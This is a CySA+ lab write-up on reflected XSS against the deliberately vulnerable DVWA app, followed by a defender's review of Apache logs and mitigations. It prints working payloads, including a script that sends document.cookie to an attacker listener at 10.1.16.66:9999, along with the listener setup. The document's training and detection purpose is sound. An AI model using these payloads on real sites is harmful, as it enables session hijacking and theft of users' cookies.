# 🛡️ Assisted Lab: Performing and Detecting Reflected XSS (DVWA)

## 📌 Overview
This lab demonstrates **Reflected Cross-Site Scripting (XSS)** against a deliberately vulnerable web application (**DVWA**) and then transitions into a **defender investigation** to identify Indicators of Compromise (IoCs) within Apache logs.

Reflected XSS occurs when malicious script is embedded in a URL or form input and is immediately reflected back by the server in the response. This can be leveraged to:
- trigger browser-side code execution (proof of vulnerability),
- **steal session cookies** (session hijacking),
- redirect victims to attacker infrastructure (exfiltration).

---

## 🎯 Objectives (CompTIA CySA+ Alignment)
- **1.2** Analyze indicators of potentially malicious activity  
- **1.3** Use appropriate tools/techniques to determine malicious activity  
- **1.4** Compare and contrast threat-intelligence and threat-hunting concepts  
- **2.4** Recommend controls to mitigate attacks and software vulnerabilities  
- **3.2** Perform incident response activities  
- **3.5** Explain concepts related to attack methodology frameworks  

---

## 🖥️ Environment

| Component | Details |
|---|---|
| Attacker VM | **KALI** (Kali Linux) |
| Web Server VM | **LAMP** (Ubuntu Server + Apache2) |
| Target App | **DVWA** |
| Target URL | `http://dvwa.structureality.com` |
| Log Location | `/var/log/apache2/access.log` |
| Attacker Listener | `python -m http.server 9999` on **10.1.16.66:9999** |

---

## 🔹 Phase 1 — Validate Reflected XSS Vulnerability (Attacker View)

### Baseline Input Test
Submitted a normal value to confirm functionality:
- Input: `testuser`
- Result: `Hello testuser`

### XSS Proof of Execution
Submitted script tag payload to trigger a browser alert:
```html
<script>alert("You have been hacked!")</script>
✅ Lab Question: The result of injecting an alert command through script tags proves what?
Answer: This site is vulnerable to XSS.

Cookie Access Demonstration
Submitted:

html
Copy code
<script>alert(document.cookie)</script>
This displayed session cookie content (e.g., PHPSESSID), showing how reflected XSS can expose session identifiers.

✅ Lab Question: What does the %2F value replace near the end of the URL?
Answer: /

🔹 Phase 2 — Simulated Phishing → Cookie Theft (Reflected XSS in Action)
Attacker Setup (KALI)
Created a basic attacker-controlled web server to receive stolen cookies:

bash
Copy code
touch index.html
python -m http.server 9999
Victim Interaction (Simulated)
A phishing-style email contained a malicious link that:

executes JavaScript in victim browser,

redirects to attacker server,

appends document.cookie into a query string.

Malicious link (encoded):

text
Copy code
http://dvwa.structureality.com/vulnerabilities/xss_r/?name=%3cscript%3ewindow.location%3d%27http%3a%2f%2f10.1.16.66%3a9999%2f%3fcookie%3d%27%2bdocument.cookie%3c%2fscript%3e
When clicked, Kali’s HTTP server received a GET request containing the victim cookie:

evidence of session ID exfiltration

a real attacker could replay the cookie to hijack the victim’s session

🔹 Phase 3 — Investigation of Reflected XSS (Defender View)
Log Review (LAMP)
Connected to the web server and reviewed Apache logs:

bash
Copy code
sudo su
cd /var/log/apache2
ls -l
Decode the Malicious Link (IoC Interpretation)
✅ Lab Question: What is the decoded version of the malicious link from the phishing email?
Answer: B

Decoded:

text
Copy code
http://dvwa.structureality.com/vulnerabilities/xss_r/?name=<script>window.location='http://10.1.16.66:9999/?cookie='+document.cookie</script>
This is a clear reflected XSS IoC because it:

injects <script> into name=,

forces browser redirect to attacker infrastructure,

exfiltrates session cookie.

🔹 Phase 4 — Identify the IoC in access.log
Attempted to grep the attacker socket directly:

bash
Copy code
grep 10.1.16.66:9999 access.log
No results occurred because the value is stored URL-encoded in the log.

Correct search using percent-encoding for : (%3a):

bash
Copy code
grep 10.1.16.66%3a9999 access.log
HTTP Response Code Evidence
✅ Lab Question: What was the HTTP response code for this log record?
Answer: 200

A 200 confirms the request was successfully processed, meaning the malicious script executed and the cookie theft redirect occurred.

🔹 Phase 5 — Recon Activity Before the Theft
To review the activity leading up to the final malicious request:

bash
Copy code
tail -n 15 access.log
(If needed: increase to 20–25 lines.)

Observed reconnaissance-style entries:

normal inputs (testuser, testuser2)

repeated visits to the reflected XSS page

common XSS test payloads including <script> and document.cookie

Common XSS IoCs Found
Presence of percent-encoded <script> tags:

%3cscript%3e ... %3c%2fscript%3e

cookie-related payloads:

alert(document.cookie)

redirect/exfil behavior:

window.location='http://10.1.16.66:9999/?cookie='+document.cookie

🔎 HTTP Referrer Analysis (Attack Flow Reconstruction)
The Apache Combined Log Format includes the HTTP referrer field, which helps reconstruct navigation and attack progression (what page a request came from).

✅ Lab Question: What is the HTTP referrer for the attack performed after the "testuser2" submission that obtained the user's session ID?
Answer:
"dvwa.structurealty.com/vulnerabilities/xss_r/"

(That attack was launched after returning to the XSS (Reflected) home page.)

🔍 Indicators of Compromise Summary
Web IoCs
<script> tag injection in parameters

URL/percent-encoding in query strings

cookie theft patterns:

document.cookie

redirect behavior:

window.location=...

Infrastructure IoCs
Attacker-controlled destination:

10.1.16.66:9999

unusual external redirection from a form submission endpoint

🛡️ Recommendations & Mitigations (2.4)
Prevent XSS
Output encoding / escaping for all reflected input (context-aware encoding)

Input validation (allowlist) for expected fields

Use templating frameworks that auto-escape output

Reduce Cookie Theft Impact
Set cookies with:

HttpOnly (prevents JS access)

Secure (HTTPS only)

SameSite (reduces CSRF + some XSS abuse chains)

Use short session lifetimes and rotate session IDs after authentication

Improve Detection
Alert on:

%3cscript%3e or <script> patterns

document.cookie strings

window.location in request parameters

repeated probing before successful exploit (recon-to-exploit sequence)

Centralize Apache logs into SIEM for correlation and detection rules
